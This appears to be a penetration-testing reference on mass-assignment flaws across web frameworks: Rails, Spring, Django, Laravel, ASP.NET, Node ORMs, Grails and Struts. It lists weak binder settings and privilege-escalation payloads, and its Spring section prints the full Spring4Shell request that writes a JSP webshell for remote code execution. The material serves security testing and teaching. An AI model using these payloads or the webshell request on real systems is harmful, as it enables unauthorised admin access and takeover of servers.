# Framework-Specific Binding & Allow/Deny-List Bypass

The binder, its default protection, how to fingerprint it, and how the allow/deny-list
fails — per stack. Match your payload **shape** to the framework (`06`).

---

## Ruby on Rails (ActiveRecord)

**Binder:** `Model.new(params)`, `create(params)`, `update(params)`,
`assign_attributes(params)`. Nested via `accepts_nested_attributes_for`.

**History:**
- **Pre-4.0:** protection was model-side `attr_accessible` (allow) / `attr_protected`
  (deny), **off by default per attribute**. The 2012 GitHub hack exploited this: the
  public-key form bound an injected `user_id` to point a key at the Rails org's
  account — `update_attributes` happily set any passed parameter
  ([GitHub, 2012](https://github.blog/2012-03-04-public-key-security-vulnerability-and-mitigation/)).
- **4.0+:** **Strong Parameters** moved the allow-list into the *controller* and made
  it mandatory: `params.require(:user).permit(:name, :bio)`. Unpermitted keys are
  dropped (and logged `Unpermitted parameters: :role`).

**Bypasses / weak spots:**
- `permit!` — permits *everything* (devs use it "temporarily").
- **Nested permit gap** — `permit(:name, prefs: {})` permits an *arbitrary* hash under
  `prefs`; if a model reads authz out of that hash, you win. Likewise
  `permit(user: {})`.
- `accepts_nested_attributes_for :roles` + `permit(roles_attributes: [...])` — bind a
  privileged associated record.
- Config `config.action_controller.action_on_unpermitted_parameters = :log` (default
  in prod) means it **silently drops**, not 400 — so a 200 tells you nothing; read
  back.

**Payload shape:** nested form `user[role]=admin` or `{"user":{"role":"admin"}}`;
nested attrs `{"user":{"roles_attributes":[{"name":"admin"}]}}`.

---

## Spring (MVC / Boot) — DataBinder + Spring4Shell

**Binder:** `WebDataBinder` binds request params onto a **command/`@ModelAttribute`**
bean or `@RequestParam` target by calling matching **setters** / nested property
paths. No default allow-list.

**Protection (opt-in):**
```java
@InitBinder
public void init(WebDataBinder b){ b.setAllowedFields("name","bio"); }   // allow
// or b.setDisallowedFields("role","class.*");                           // deny (fragile)
```

**Bypasses / weak spots:**
- **Missing `@InitBinder`** → every bean setter binds. `isAdmin=true&role=ADMIN`.
- **Nested/dotted property binding** — Spring walks `address.city`,
  `account.owner.id`; bind deep privileged properties via dotted keys.
- **Spring4Shell (CVE-2022-22965) ★** — the deny-list that blocked the `class`
  property descriptor ignored `class.module.classLoader.*` (introduced by
  `Class.getModule()` on JDK 9+). Autobinding onto class-loader properties lets an
  attacker reconfigure Tomcat's `AccessLogValve` to write a JSP webshell → **RCE**:
  ```
  class.module.classLoader.resources.context.parent.pipeline.first.pattern=
      <%Runtime.getRuntime().exec(request.getParameter("c"));%>
  &class.module.classLoader.resources.context.parent.pipeline.first.suffix=.jsp
  &class.module.classLoader.resources.context.parent.pipeline.first.directory=webapps/ROOT
  &class.module.classLoader.resources.context.parent.pipeline.first.prefix=shell
  &class.module.classLoader.resources.context.parent.pipeline.first.fileDateFormat=
  ```
  Conditions: Spring < 5.3.18 / 5.2.20, JDK 9+, WAR deployed on Tomcat, `@ModelAttribute`
  POJO binding reachable. The fix hardened `CachedIntrospectionResults` to allow only
  `name`-style class properties
  ([Rapid7](https://www.rapid7.com/blog/post/ra-cve-2022-22965-analysis/),
  [SentinelOne](https://www.sentinelone.com/vulnerability-database/cve-2022-22965/)).
  This is the same OGNL/property-path machinery as the `../el-ognl-injection` skill —
  go there for the gadget chains and detection (`^class\.module\.classLoader\.`).

**Payload shape:** form `role=ADMIN`, dotted `account.owner.id=1`, or JSON onto the DTO.

---

## Django

**Binder:** `ModelForm` (`fields`/`exclude`), `Model(**data)`, DRF
`ModelSerializer`. Protection is the form/serializer field list.

**Bypasses / weak spots:**
- `class Meta: fields = '__all__'` ★ — binds **every** model field, including
  `is_staff`, `is_superuser`, `is_active`.
- `exclude = (...)` deny-list — forgets a new sensitive column as the model grows.
- DRF serializer without explicit `read_only_fields` — writable `is_staff`.
- `Model.objects.create(**request.data)` / `update(**request.data)` — raw, no filter.

**Payload:** form or DRF JSON `{"username":"bob","is_superuser":true}`.

---

## Laravel (Eloquent)

**Binder:** `Model::create($data)`, `->update($data)`, `->fill($data)`,
`->forceFill($data)`.

**Protection:** `$fillable` (allow-list) **or** `$guarded` (deny-list) on the model.

**Bypasses / weak spots:**
- `protected $guarded = [];` ★ — empty deny-list ⇒ **nothing guarded** ⇒ every column
  bindable. Common "quick fix" that disables protection entirely.
- `Model::unguard();` ★ — global switch disabling all mass-assignment restrictions;
  if left in a bootstrap/seeder/test path that runs in prod, everything binds
  ([Securing Laravel](https://larasec.substack.com/p/in-depth-mass-assignment-vulnerabilities)).
- `->forceFill()` / `->forceCreate()` — bypass guarding by design.
- Fillable **JSON/array column** holding authz (`settings`, `meta`) — the column is
  fillable, so `{"settings":{"role":"admin"}}` binds the whole blob.
- `$guarded` precedence: an empty `$guarded` allows all **regardless of `$fillable`**.

**Payload shape:** nested form `user[role]=admin` or JSON `{"is_admin":true}`.

---

## ASP.NET (MVC / Core) — over-posting

**Binder:** model binding onto action parameters; `TryUpdateModel`, `UpdateModel`,
`[FromBody]`/`[FromForm]` onto an entity.

**Protection:** `[Bind(Include="Name,Bio")]` (allow), `[Bind(Exclude=...)]`,
`[BindNever]`/`[Editable(false)]` attributes, or a dedicated **view model/DTO**.

**Bypasses / weak spots:**
- Binding straight onto the **EF entity** (no view model) ⇒ post extra columns
  (`IsAdmin`, `Balance`) and they bind — classic over-posting.
- `[Bind(Exclude=...)]` deny-list — misses new properties.
- `TryUpdateModel(user)` with no include list.

**Payload:** form `Name=Bob&IsAdmin=true&Balance=99999` or JSON.

---

## Node.js ORMs

### Mongoose (MongoDB)
**Binder:** `new Model(req.body)`, `Model.create(req.body)`, `doc.set(req.body)`,
`Model.findOneAndUpdate(filter, req.body)`, `updateOne(filter, req.body)`.
- Schema `strict:true` (default) **drops keys not in the schema** — so *undefined*
  keys are safe, but any **defined-but-privileged** key (`role`, `isAdmin` declared in
  the schema) binds. Devs declare these fields, then pass `req.body` wholesale.
- `findOneAndUpdate(f, req.body)` with operators: an attacker-supplied `$set`/`$rename`
  inside the body can reach fields (overlaps `../nosqli`).

**Payload:** `{"username":"bob","isAdmin":true,"role":"admin"}`.

### Sequelize (SQL)
**Binder:** `Model.create(req.body)`, `instance.update(req.body)`.
- **Default binds all model attributes.** The allow-list is the optional second arg
  `{fields:['name','bio']}` — routinely omitted.
- `instance.set(req.body); instance.save()` — same exposure.

**Payload:** `{"name":"Bob","role":"admin","balance":99999}`.

### TypeORM
**Binder:** `repo.create(req.body)`, `repo.merge(entity, req.body)`,
`repo.save({...req.body})`. No built-in allow-list; maps any matching entity property.

---

## Grails (GORM) / Struts 2

**Grails:** `new Domain(params)`, `domain.properties = params`, `bindData`. Protect
with the `bindable:false` constraint or `bindData(obj, params, [include:['name']])`.
Default data binding binds all matching properties → set `role`/`enabled` directly.
Payload: form `role=admin` or `author.id=1`.

**Struts 2:** the `ParametersInterceptor` binds request params onto the action/value
stack via **OGNL** (`user.role=admin`). This is the same engine behind many Struts
RCEs (OGNL expression injection) — see `../el-ognl-injection`. Restrict with
`excludeParams` / `ParameterNameAware`. Payload: `user.role=admin`,
`user.roles[0]=admin`.

---

## Quick fingerprint → shape table

| Clue | Framework | Try shape |
|------|-----------|-----------|
| `authenticity_token`, `_method`, `user[...]` params | Rails | `user[role]=admin` / nested JSON |
| `JSESSIONID`, `.action`, whitelabel error, `_csrf` | Spring/Struts | dotted `a.b=`, `class.module.classLoader` |
| `csrfmiddlewaretoken`, `/admin/` Django login | Django | `{"is_superuser":true}` |
| `XSRF-TOKEN`, `laravel_session`, `_token` | Laravel | `{"is_admin":true}` / `user[role]=` |
| `__RequestVerificationToken`, `.aspx`/`ASP.NET` | ASP.NET | `IsAdmin=true` form/JSON |
| `connect.sid`, JSON-only API, `_id`/`__v` in responses | Node Mongoose | `{"isAdmin":true}` |
| SQL `id` + `createdAt`/`updatedAt` camelCase in JSON | Node Sequelize/TypeORM | `{"role":"admin"}` |
